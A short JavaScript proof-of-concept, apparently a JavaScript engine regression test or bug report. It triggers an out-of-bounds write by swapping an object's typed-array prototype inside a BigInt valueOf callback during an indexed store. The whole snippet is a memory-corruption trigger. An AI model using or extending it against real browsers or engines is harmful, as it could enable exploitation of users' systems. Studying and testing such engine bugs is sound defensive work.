const ta = new BigUint64Array();
const o = {
  __proto__: ta,
};
const evil = {
  valueOf() {
    Object.setPrototypeOf(o, {});
    // After this, the TypedArray is no longer in the prototype chain.
    return -4n;
  },
};

o[1960] = evil; // OOB write
